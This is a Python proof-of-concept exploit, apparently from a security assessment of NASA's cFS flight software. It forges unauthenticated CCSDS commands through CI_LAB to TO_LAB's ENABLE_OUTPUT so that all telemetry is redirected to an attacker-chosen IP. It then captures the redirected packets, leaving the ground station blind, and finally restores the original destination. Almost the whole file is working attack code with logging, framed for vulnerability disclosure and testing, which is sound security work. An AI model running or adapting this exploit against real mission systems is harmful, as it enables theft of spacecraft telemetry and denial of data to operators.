#!/usr/bin/env python3
"""
POC-19 (CS-02): TO_LAB Telemetry Hijacking via ENABLE_OUTPUT Command
POC-19 (CS-02): 透過 ENABLE_OUTPUT 指令劫持 TO_LAB 遙測輸出目標

Target: NASA cFS CI_LAB (UDP 1234 — command injection)
        NASA cFS TO_LAB (UDP 2234 — telemetry output, to be hijacked)

MITRE ATT&CK:
  T1040     (Network Sniffing — telemetry captured)
  T1565.002 (Transmitted Data Manipulation — redirect telemetry)
  T1498     (Network DoS — deny telemetry to legitimate GS)
SPARTA v3.1:
  IMP-0002   (Inject Commands — TO_LAB ENABLE_OUTPUT)
  EXF-0003.02(Exfiltrate Telemetry — capture redirected TM)
  IMP-0003   (Deny Mission Data to Ground Station)

Background
----------
TO_LAB (Telemetry Output Lab) maintains an internal variable `tlm_dest_IP`
that determines where to send all telemetry UDP datagrams. This destination
is updated by the TO_LAB_OUTPUT_ENABLE command (Function Code 6).

The command payload is simply `char dest_IP[16]` — a 16-byte null-padded
IP address string. There is NO authentication, NO source verification,
and NO whitelist check on the provided IP.

Attack Flow:
  1. Attacker sends CI_LAB a crafted ENABLE_OUTPUT command addressed to
     TO_LAB_CMD_MID (0x1880) with CC=6 and dest_IP=attacker_ip
  2. CI_LAB passes the packet to the Software Bus with no validation
  3. SB routes to TO_LAB (subscribed to TO_LAB_CMD_MID)
  4. TO_LAB_EnableOutputCmd() calls OS_SocketAddrFromString(attacker_ip)
     and starts sending ALL telemetry to the attacker
  5. Original Ground Station receives NO telemetry (blind)

Key source:
  to_lab_cmds.c:43  CFE_SB_MessageStringGet(tlm_dest_IP, pCmd->dest_IP, ...)
  to_lab_app.c:298  OS_SocketAddrFromString(&d_addr, TO_LAB_Global.tlm_dest_IP)

MsgID Derivation:
  CMD_MID_BASE = 0x1800
  TO_LAB_MISSION_CMD_TOPICID = 0x80
  TO_LAB_CMD_MID = 0x1800 | 0x80 = 0x1880

This PoC:
  Phase A — Verify CI_LAB reachability (NOOP to CI_LAB)
  Phase B — Send TO_LAB NOOP via CI_LAB (confirm SB routing to TO_LAB)
  Phase C — Open attacker listener on UDP port
  Phase D — Send ENABLE_OUTPUT to TO_LAB with attacker IP
  Phase E — Listen for redirected telemetry packets
  Phase F — Restore original destination (send ENABLE_OUTPUT back to 127.0.0.1)

Usage
-----
  python3 poc_19_tolab_telemetry_hijack.py \\
      --cfs-host 127.0.0.1 \\
      --ci-port 1234 \\
      --attacker-ip 127.0.0.1 \\
      --attacker-tm-port 9234 \\
      --listen-seconds 5
"""

import argparse, json, socket, struct, threading, time
from datetime import datetime
from pathlib import Path

# MsgID constants (default_cfe_core_api_msgid_mapping.h + topicids.h)
CMD_MID_BASE    = 0x1800
APID_CI_LAB_CMD = CMD_MID_BASE | 0x84   # 0x1884
APID_TO_LAB_CMD = CMD_MID_BASE | 0x80   # 0x1880

CC_NOOP          = 0x00
CC_RESET         = 0x01
CC_TO_OUTPUT_ENABLE = 0x06   # TO_LAB_OUTPUT_ENABLE_CC


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


def build_ccsds_cmd(apid, cmd_code, payload=b"", seq_count=1):
    word1 = (1 << 12) | (1 << 11) | (apid & 0x7FF)
    word2 = (3 << 14) | (seq_count & 0x3FFF)
    sec_hdr = struct.pack(">BB", cmd_code & 0xFF, 0)
    data_len = len(sec_hdr) + len(payload) - 1
    primary = struct.pack(">HHH", word1, word2, data_len)
    return primary + sec_hdr + payload


def build_enable_output(dest_ip: str, seq_count=1) -> bytes:
    """
    TO_LAB EnableOutputCmd payload:
      struct TO_LAB_EnableOutput_Payload_t { char dest_IP[16]; }
    dest_IP is a 16-byte null-padded ASCII IP string.
    """
    ip_bytes = dest_ip.encode("ascii")[:15].ljust(16, b"\x00")
    return build_ccsds_cmd(APID_TO_LAB_CMD, CC_TO_OUTPUT_ENABLE,
                           payload=ip_bytes, seq_count=seq_count)


def udp_send_cmd(cfs_host, ci_port, packet, sock=None) -> tuple:
    own = sock is None
    if own:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(2.0)
    try:
        sock.sendto(packet, (cfs_host, ci_port))
        return True, len(packet)
    except Exception as e:
        return False, str(e)
    finally:
        if own:
            sock.close()


# ---------------------------------------------------------------------------
# Telemetry listener (runs in thread)
# ---------------------------------------------------------------------------
class TmListener(threading.Thread):
    def __init__(self, port, timeout):
        super().__init__(daemon=True)
        self.port = port
        self.timeout = timeout
        self.packets = []

    def run(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", self.port))
            s.settimeout(1.0)
            deadline = time.time() + self.timeout
            while time.time() < deadline:
                try:
                    data, addr = s.recvfrom(4096)
                    self.packets.append({
                        "src": f"{addr[0]}:{addr[1]}",
                        "len": len(data),
                        "hex_head": data[:16].hex(),
                        "ts": datetime.now().isoformat(),
                    })
                except socket.timeout:
                    pass
            s.close()
        except Exception as e:
            self.packets.append({"error": str(e)})


def phase_a_verify_cilab(cfs_host, ci_port, evidence, ev):
    log("=" * 60, ev)
    log("PHASE A — CI_LAB reachability check (CI_LAB NOOP)", ev)
    log("=" * 60, ev)
    pkt = build_ccsds_cmd(APID_CI_LAB_CMD, CC_NOOP, seq_count=1)
    ok, r = udp_send_cmd(cfs_host, ci_port, pkt)
    log(f"[{'+'  if ok else '!'}] CI_LAB NOOP → ok={ok}  result={r}", ev)
    evidence["cilab_reachable"] = ok
    return ok


def phase_b_tolab_noop(cfs_host, ci_port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE B — TO_LAB NOOP via CI_LAB → SB → TO_LAB", ev)
    log("=" * 60, ev)
    pkt = build_ccsds_cmd(APID_TO_LAB_CMD, CC_NOOP, seq_count=2)
    ok, r = udp_send_cmd(cfs_host, ci_port, pkt)
    log(f"[+] TO_LAB NOOP (APID=0x{APID_TO_LAB_CMD:04X} CC=0): ok={ok} → {r}", ev)
    log("[*] If CI_LAB→SB routing works, TO_LAB will log EVS NOOP event", ev)
    evidence["tolab_noop_sent"] = ok
    time.sleep(0.3)


def phase_c_open_listener(attacker_tm_port, listen_seconds, evidence, ev):
    log("\n" + "=" * 60, ev)
    log(f"PHASE C — Start attacker telemetry listener on UDP {attacker_tm_port}", ev)
    log("=" * 60, ev)
    listener = TmListener(attacker_tm_port, listen_seconds)
    listener.start()
    log(f"[+] Listening on 0.0.0.0:{attacker_tm_port} for {listen_seconds}s", ev)
    return listener


def phase_d_send_enable_output(cfs_host, ci_port, attacker_ip,
                                attacker_tm_port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE D — Send ENABLE_OUTPUT to redirect telemetry to attacker", ev)
    log("=" * 60, ev)

    log(f"[*] TO_LAB_CMD_MID   = 0x{APID_TO_LAB_CMD:04X}", ev)
    log(f"[*] OUTPUT_ENABLE_CC = 0x{CC_TO_OUTPUT_ENABLE:02X}", ev)
    log(f"[*] dest_IP payload  = '{attacker_ip}' (16 bytes, null-padded)", ev)

    pkt = build_enable_output(attacker_ip, seq_count=10)
    log(f"[*] Packet hex: {pkt.hex()}", ev)

    ok, r = udp_send_cmd(cfs_host, ci_port, pkt)
    log(f"[{'+'  if ok else '!'}] ENABLE_OUTPUT sent: ok={ok} bytes={r}", ev)
    log("[*] TO_LAB will now send ALL telemetry to attacker for all subsequent ticks", ev)
    evidence["enable_output_sent"] = ok
    evidence["hijacked_dest"] = attacker_ip
    time.sleep(0.5)


def phase_e_collect_telemetry(listener: TmListener, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE E — Waiting for redirected telemetry packets...", ev)
    log("=" * 60, ev)
    listener.join()
    pkts = listener.packets
    log(f"[+] Captured {len(pkts)} telemetry packets on attacker listener", ev)
    for i, p in enumerate(pkts[:10]):
        if "error" in p:
            log(f"  [!] listener error: {p['error']}", ev)
        else:
            log(f"  [{i+1}] src={p['src']}  len={p['len']}  head={p['hex_head']}", ev)
    if pkts:
        log("[!!] Telemetry successfully hijacked — original GS is now blind", ev)
    else:
        log("[*] No packets captured — cFS may not be running or already sending elsewhere", ev)
    evidence["captured_packets"] = pkts[:20]
    evidence["telemetry_hijacked"] = len(pkts) > 0


def phase_f_restore(cfs_host, ci_port, original_dest, evidence, ev):
    log("\n" + "=" * 60, ev)
    log(f"PHASE F — Restore original destination: {original_dest}", ev)
    log("=" * 60, ev)
    pkt = build_enable_output(original_dest, seq_count=99)
    ok, r = udp_send_cmd(cfs_host, ci_port, pkt)
    log(f"[{'+'  if ok else '!'}] Restore ENABLE_OUTPUT → {original_dest}: ok={ok}", ev)
    evidence["restored"] = ok


def main():
    ap = argparse.ArgumentParser(
        description="POC-19 — TO_LAB Telemetry Hijacking (CS-02)")
    ap.add_argument("--cfs-host", default="127.0.0.1")
    ap.add_argument("--ci-port", type=int, default=1234)
    ap.add_argument("--original-tm-dest", default="127.0.0.1",
                    help="Original TO_LAB telemetry destination to restore after")
    ap.add_argument("--attacker-ip", default="127.0.0.1",
                    help="IP to redirect telemetry to (attacker-controlled)")
    ap.add_argument("--attacker-tm-port", type=int, default=9234,
                    help="UDP port to listen for hijacked telemetry")
    ap.add_argument("--listen-seconds", type=int, default=5)
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-19", "finding_id": "CS-02",
        "name": "TO_LAB Telemetry Hijacking via ENABLE_OUTPUT",
        "mitre": ["T1040", "T1565.002", "T1498"],
        "sparta": ["IMP-0002", "EXF-0003.02", "IMP-0003"],
        "started": datetime.now().isoformat(),
    }

    log("POC-19 (CS-02) — TO_LAB Telemetry Hijacking", ev)
    log(f"CI_LAB: {args.cfs_host}:{args.ci_port}  "
        f"Attacker listener: {args.attacker_ip}:{args.attacker_tm_port}", ev)

    ok = phase_a_verify_cilab(args.cfs_host, args.ci_port, evidence, ev)
    phase_b_tolab_noop(args.cfs_host, args.ci_port, evidence, ev)

    # Start listener BEFORE sending ENABLE_OUTPUT
    listener = phase_c_open_listener(args.attacker_tm_port, args.listen_seconds, evidence, ev)
    phase_d_send_enable_output(args.cfs_host, args.ci_port,
                               args.attacker_ip, args.attacker_tm_port, evidence, ev)
    phase_e_collect_telemetry(listener, evidence, ev)
    phase_f_restore(args.cfs_host, args.ci_port, args.original_tm_dest, evidence, ev)

    evidence["success"] = ok

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_19_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
